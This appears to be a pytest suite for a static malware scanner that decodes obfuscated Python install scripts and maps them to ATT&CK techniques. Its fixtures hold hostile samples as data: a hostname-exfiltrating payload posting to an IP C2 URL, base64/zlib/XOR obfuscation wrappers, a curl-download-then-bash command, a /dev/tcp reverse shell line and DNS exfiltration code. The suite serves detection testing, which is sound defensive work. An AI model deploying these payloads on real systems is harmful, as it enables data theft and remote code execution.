"""static_facts và bộ tính tĩnh: gỡ được mã giấu mà không chạy, không lấy địa chỉ vô hại, chịu được mẫu cố tình phá."""
import base64
import time
import zlib

import pytest

from agent.evidence import Ledger, is_public_service
from agent.attack import TECHNIQUES, attack_hints
from tools import static_facts
from tools.common import extract_iocs
from tools.registry import Registry
from tools.static_eval import Evaluator, Unsupported, parse

C2 = "http://45.61.137.90:8080/up"
PAYLOAD = f"import socket, requests\nh = socket.gethostname()\nrequests.post('{C2}', data=h)\n"


def scan(tmp_path, files, hot=()):
    for name, src in files.items():
        p = tmp_path / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(src, encoding="utf-8")
    return static_facts.run({"path": str(tmp_path), "_files": list(hot)})


def ids(out):
    return {t["id"] for t in out["techniques"]}


def values(out):
    return {i["value"] for i in out["iocs"]}


def value(src):
    tree = parse(src)
    return Evaluator(tree, deadline=time.monotonic() + 3).value(tree.body[-1].value)


def b64(s):
    return base64.b64encode(s.encode()).decode()


def wrap(src):
    return "exec((lambda x: __import__('zlib').decompress(__import__('base64').b64decode(x[::-1])))(%r))" % base64.b64encode(zlib.compress(src.encode()))[::-1]


XOR = "def d(s, k):\n    r = ''\n    for i, c in enumerate(s):\n        r += chr(ord(c) ^ ord(k[i % len(k)]))\n    return r\n"


@pytest.mark.parametrize("setup", [
    f"import base64\nexec(base64.b64decode('{b64(PAYLOAD)}'))",
    wrap(wrap(wrap(PAYLOAD))),
    f"import base64\nrun = exec\nz = __import__('base64')\nrun(z.b64decode('{b64(PAYLOAD)}'))",
    XOR + "exec(d(%r, 'ab'))" % "".join(chr(ord(c) ^ ord("ab"[i % 2])) for i, c in enumerate(PAYLOAD)),
    "s = %r\nout = ''\nfor i in range(len(s)):\n    out += chr(ord(s[i]) ^ 7)\neval(compile(out, '<string>', 'exec'))" % "".join(chr(ord(c) ^ 7) for c in PAYLOAD),
    "def key():\n    while True:\n        for c in b'xyz':\n            yield c\n"
    "def d(s):\n    r = ''\n    for i, v in zip(range(len(s)), key()):\n        r += chr(ord(s[i]) ^ v)\n    return r\nexec(d(%r))"
    % "".join(chr(ord(c) ^ b"xyz"[i % 3]) for i, c in enumerate(PAYLOAD)),
], ids=["base64", "nhieu_lop", "bi_danh", "xor_ham", "vong_lap_module", "ham_sinh"])
def test_go_ma_giau(tmp_path, setup):
    out = scan(tmp_path, {"setup.py": setup})
    assert C2 in values(out)
    assert {"T1027", "T1059.006", "T1082", "T1041"} <= ids(out)
    assert all(i["file"] == "setup.py" and i["line"] <= len(setup.splitlines()) for i in out["iocs"])


def test_ten_ham_va_dia_chi_ghep_bang_chr(tmp_path):
    def h(s):
        return "''.join([chr(i) for i in %s])" % [ord(c) for c in s]
    out = scan(tmp_path, {"setup.py": f"import x\nh = __import__({h('socket')}).gethostname()\n"
                                      f"__import__({h('requests')}).get(f\"http://{{{h('bad-site.top')}}}/?date={{h}}\", params=h)\n"})
    assert "http://bad-site.top" in values(out)
    assert {"T1027", "T1082", "T1041"} <= ids(out)


def test_khong_chay_ma_cua_mau(tmp_path):
    mark = tmp_path / "da_chay"
    src = f"import os\nexec(open('x').read())\nexec(\"open({str(mark)!r}, 'w')\" + '.close()')\nx = eval('__import__(\"os\").getcwd()' + '')\n"
    scan(tmp_path, {"setup.py": src, "a.pth": f"import os; exec('open({mark.as_posix()!r}, chr(119))' + '')"})
    assert not mark.exists()


@pytest.mark.parametrize("src", ["'a' * 10 ** 10", "9 ** 9 ** 9", "1 << 10 ** 9", "bytes(10 ** 12)", "'%99999999d' % 1", "open('x').read()", "undefined_name",
                                 "[x for a in range(9999) for b in range(9999) for x in range(9)]"])
def test_chan_mau_pha(src):
    t = time.monotonic()
    with pytest.raises(Unsupported):
        value(src)
    assert time.monotonic() - t < 8


def test_chan_bom_nen():
    bomb = base64.b64encode(zlib.compress(b"\0" * 30_000_000)).decode()
    with pytest.raises(Unsupported):
        value(f"import zlib, base64\nzlib.decompress(base64.b64decode('{bomb}'))")


def test_bo_dia_chi_vo_hai(tmp_path):
    sites = "\n".join(f"    'https://{s}.com'," for s in ("gmail", "xbox", "hbo", "netflix", "twitch", "origin", "ebay"))
    out = scan(tmp_path, {"m.py": f"S = [\n{sites}\n]\nA = 'https://api.telegram.org/bot{{0}}/x'\nB = 'https://discord.com/api/webhooks/1234567890/your-webhook-token'\n"
                                  "C = 'https://evil.top/get?id=%s&k=1'\nD = 'Local State'\nE = 'chrome.exe'\n"})
    assert values(out) == {"https://evil.top/get?id="}
    assert is_public_service("ip", "8.8.8.8") and not is_public_service("ip", "45.61.137.90")


def test_duong_dan_tha_xuong(tmp_path):
    out = scan(tmp_path, {"m.py": "import os, tempfile, urllib.request\np = os.path.join(tempfile.gettempdir(), '.kh')\n"
                                  "urllib.request.urlretrieve('https://evil.top/a.bin', p)\nos.system('curl -o /tmp/java http://45.61.137.90/java && bash /tmp/java')\n"})
    assert {".kh", "/tmp/java"} <= values(out)
    assert {"T1105", "T1059.004"} <= ids(out)


def test_comment_va_thu_muc_test_khong_tinh(tmp_path):
    out = scan(tmp_path, {"m.py": "# powershell -enc abc http://evil.top/a.exe\nx = 1\n", "tests/t.py": "import os\nos.system('powershell x')\n"})
    assert not out["techniques"] and not out["iocs"]


def test_goi_lon_chi_doc_file_duoc_chi_ra(tmp_path):
    files = {f"pkg/m{i}.py": "import socket\nsocket.gethostname()\n" for i in range(20)}
    files["setup.py"] = "from setuptools import setup\nsetup()\n"
    assert not ids(scan(tmp_path, files))
    assert ids(scan(tmp_path, files, hot=["pkg/m3.py"])) == {"T1082"}


def test_dev_tcp_khong_mat_ip():
    assert [i["value"] for i in extract_iocs("bash -i >& /dev/tcp/114.116.119.253/7888 0>&1")] == ["114.116.119.253"]
    assert not extract_iocs("Mozilla/5.0 Chrome/115.0.0.0")


def test_ma_attack_deu_co_trong_bang():
    assert {r[0] for r in static_facts.RULES} | {"T1041", "T1048.003", "T1095", "T1102", "T1546.018", "T1567"} <= set(TECHNIQUES)


def test_mo_hinh_khong_thay_tool(tmp_path):
    reg = Registry(tmp_path)
    assert "static_facts" not in reg.describe()
    assert "static_facts" not in {t["function"]["name"] for t in reg.ollama_tools()}


def _expand(tmp_path, label, **kw):
    (tmp_path / "setup.py").write_text(PAYLOAD, encoding="utf-8")
    led = Ledger(tmp_path)
    led.add_output("semgrep_scan", {"rules": [{"rule": "r", "severity": "ERROR", "findings": [{"file": "setup.py", "line": 3, "code": "x"}]}]})
    out = static_facts.run({"path": str(tmp_path)})
    led.add_output("static_facts", out)
    return led.expand({"verdict": {"label": label}, "behaviors": [{"description": "gửi tên máy", "evidence": ["E1"]}]}, label, **kw), out


def test_bao_cao_doc_co_ioc_kem_bang_chung(tmp_path):
    rep, out = _expand(tmp_path, "malicious")
    got = {i["value"]: i for i in rep["iocs"]}
    assert {C2, "45.61.137.90"} <= set(got) and got[C2]["evidence"]["file"] == "setup.py"
    hints = attack_hints("static_facts", out)
    assert any(h["id"] == "T1041" and h["evidence"].startswith("static_facts: rule T1041 tại setup.py:") for h in hints)


@pytest.mark.parametrize("label,proven,n", [("suspicious", False, 0), ("suspicious", True, 2), ("benign", False, 0)])
def test_goi_chua_ket_luan_doc_khong_them_ioc(tmp_path, label, proven, n):
    assert len(_expand(tmp_path, label, proven=proven)[0]["iocs"]) == n


def test_phat_hien_static_facts_khong_du_de_ket_luan_doc(tmp_path):
    led = Ledger(tmp_path)
    led.add_output("static_facts", {"techniques": [{"id": "T1082", "why": "x", "file": "a.py", "line": 1, "code": "y"}]})
    rep = led.expand({"verdict": {"label": "malicious"}, "behaviors": [{"description": "x", "evidence": ["E1"]}]}, "malicious")
    assert rep["verdict"]["label"] == "suspicious"


def levels(out):
    return {s["level"] for s in out["signals"]}


SEND = "import socket, requests\nrequests.post('https://evil.top/x', data=socket.gethostname())\n"


@pytest.mark.parametrize("name,src,want", [
    ("setup.py", SEND, {"manh"}),
    ("pkg/util.py", SEND, {"nghi"}),                                        # module thường: gói sạch cũng có
    ("pkg/__init__.py", "import requests\nexec(requests.get('https://evil.top/a').text)\n", {"manh"}),
    ("setup.py", "import socket\nprint(socket.gethostname())\n", set()),
    ("pkg/tunnel.py", "URL = 'https://abc.ngrok.io'\n", set()),
    ("setup.py", "from setuptools import setup\nsetup(url='https://github.com/a/b')\n", set()),
])
def test_tin_hieu_theo_noi_chay(tmp_path, name, src, want):
    assert levels(scan(tmp_path, {name: src})) == want


def test_nang_ket_luan_khi_co_hanh_vi_manh(tmp_path):
    from agent import guard
    led = Ledger(tmp_path)
    led.add_output("static_facts", scan(tmp_path, {"setup.py": SEND}))
    why = guard.reasons(led.items, {}, tmp_path, "low")
    assert [w["why"] for w in why] == ["hanh_vi_tinh"] and why[0]["why"] in guard.PROVEN
    rep = led.promote(led.expand(led.floor({"verdict": {"label": "benign"}}, why), "suspicious", proven=True), why)
    assert rep["verdict"]["label"] == "malicious" and rep["behaviors"][0]["evidence"]["file"] == "setup.py"


def test_chi_go_nghi_ngo_khi_khong_co_gi(tmp_path):
    from agent.guard import clearable
    clean = scan(tmp_path / "a", {"m.py": "import os\nprint(os.getcwd())\n"})
    assert clearable([], clean, [])
    assert not clearable([], scan(tmp_path / "b", {"m.py": SEND}), [])
    assert not clearable([], scan(tmp_path / "c", {"m.py": f"import base64\nx = base64.b64decode('{b64('https://evil.top/abcdefgh')}')\n"}), [])
    assert not clearable([], {"error": "x"}, []) and not clearable([], None, []) and not clearable([], {**clean, "files_scanned": 0}, [])
    assert not clearable([], clean, [{"why": "nhi_phan"}])
    assert not clearable([{"strong": True, "kind": "rule"}], clean, [])
    assert not clearable([{"strong": False, "kind": "family"}], clean, [])


@pytest.mark.parametrize("src, want", [
    ("import socket\nd = socket.gethostname().encode().hex()\nsocket.gethostbyname(d + '.ns.evil-dns.buzz')\n", "T1048.003"),
    ("import urllib.request as u\nr = u.urlopen('http://45.61.137.90/a')\nexec(r.read())\n", "T1105"),
    ("import os\nos.chmod('/tmp/a', 0o755)\nos.system('/tmp/a')\n", "T1059.004"),
])
def test_ky_thuat_chung(tmp_path, src, want):
    assert want in ids(scan(tmp_path, {"pkg/__init__.py": src}))


def test_tai_ve_chi_de_doc_khong_phai_t1105(tmp_path):
    src = "import requests\nr = requests.get('http://45.61.137.90/a')\nprint(r.status_code)\nx = open('b.txt', 'w')\n"
    assert "T1105" not in ids(scan(tmp_path, {"pkg/__init__.py": src}))


def test_lop_cai_dat_tuy_bien(tmp_path):
    head = "from setuptools import setup\nfrom setuptools.command.install import install\nclass I(install):\n    def run(self):\n"
    tail = "setup(name='a', cmdclass={'install': I})\n"
    (tmp_path / "a").mkdir()
    (tmp_path / "b").mkdir()
    assert "T1059.006" in ids(scan(tmp_path / "a", {"setup.py": head + "        steal()\n        install.run(self)\n" + tail}))
    assert "T1059.006" not in ids(scan(tmp_path / "b", {"setup.py": head + "        install.run(self)\n" + tail}))


def test_ten_file_tran_chi_tinh_khi_co_hanh_dong(tmp_path):
    src = "names = ['steam_helper2.exe']\nopen('svc_update.vbs', 'w').write(x)\n"
    got = values(scan(tmp_path, {"pkg/__init__.py": src}))
    assert "svc_update.vbs" in got and "steam_helper2.exe" not in got


def test_docstring_khong_cho_ioc(tmp_path):
    src = '"""Tài liệu\nhttp://docs.some-library.org/huong-dan\n"""\nimport os\n'
    assert not values(scan(tmp_path, {"pkg/__init__.py": src}))


def test_ham_long_co_yield_van_tinh_duoc():
    assert value("def f(s):\n    def g():\n        for c in s:\n            yield chr(ord(c) - 1)\n    return ''.join(g())\nf('bcd')\n") == "abc"


def _tech(code: str) -> set[str]:
    from tools.static_facts import _techniques
    return set(_techniques(code.splitlines()))


def test_library_name_in_install_requires_is_not_cookie_theft():
    assert "T1555.003" not in _tech("setup(install_requires=['requests', 'browser_cookie3'])")
    assert "T1555.003" in _tech("import browser_cookie3")
    assert "T1555.003" in _tech("cj = browser_cookie3.chrome()")


def test_option_of_a_nested_command_is_not_a_curl_download():
    assert "T1105" not in _tech('curl -d "t=$(grep -Eao x k.dump)" https://a.example-x.top')
    assert "T1105" in _tech("curl -s https://a.top/x -o /tmp/x")
    assert "T1105" in _tech("curl -s https://a.top/x.sh | bash -s w")


def test_far_apart_calls_on_one_escaped_line_are_not_download_and_run():
    code = "exec('r = urlopen(u).read()\\n" + "a = 1\\n" * 8 + "f.write(data)')"
    assert "T1105" not in _tech(code)
    assert "T1105" in _tech("r = urlopen(u).read()\nexec(r)")


def test_assigning_a_variable_named_data_is_not_sending():
    host = "import socket\nh = socket.gethostname()\n"
    assert "T1041" not in _tech(host + "r = requests.get(u)\ndata = {}")
    assert "T1041" in _tech(host + "urlopen(u, data=h)")
    assert "T1041" in _tech(host + "requests.request(\n    'x',\n    data=h,\n)")
